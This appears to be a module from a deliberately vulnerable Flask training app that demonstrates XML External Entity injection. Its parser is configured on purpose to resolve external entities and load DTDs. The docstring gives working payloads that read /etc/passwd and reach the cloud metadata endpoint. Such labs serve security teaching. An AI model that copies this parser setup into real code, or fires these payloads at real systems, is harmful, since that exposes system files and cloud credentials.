"""
modules/vulnerable_app_modules/xxe.py
VULNERABILITY: XML External Entity Injection (XXE) — A05:2021
  - XML parser has resolve_entities=True and load_dtd=True
  - External entity declarations in DOCTYPE are processed
EXPLOIT (file read):
  <?xml version="1.0"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <user><name>&xxe;</name></user>

EXPLOIT (SSRF via XML):
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
"""
from flask import Blueprint, request, render_template

xxe_bp = Blueprint('xxe', __name__)


@xxe_bp.route('/xxe', methods=['GET', 'POST'])
def xxe():
    result = None; error = None; raw_xml = ''
    if request.method == 'POST':
        raw_xml = request.form.get('xml', '')
        try:
            from lxml import etree
            # !! VULNERABLE !! — entities and DTD loading enabled
            parser = etree.XMLParser(
                resolve_entities=True,
                load_dtd=True,
                no_network=False
            )
            tree   = etree.fromstring(raw_xml.encode(), parser)
            result = etree.tostring(tree, pretty_print=True).decode()
        except ImportError:
            # Fallback if lxml not installed — demonstrate the concept
            try:
                import xml.etree.ElementTree as ET
                root   = ET.fromstring(raw_xml)
                result = ET.tostring(root, encoding='unicode')
            except Exception as e:
                error = str(e)
        except Exception as e:
            error = str(e)
    return render_template('vulnerable/xxe.html', result=result, error=error, raw_xml=raw_xml)
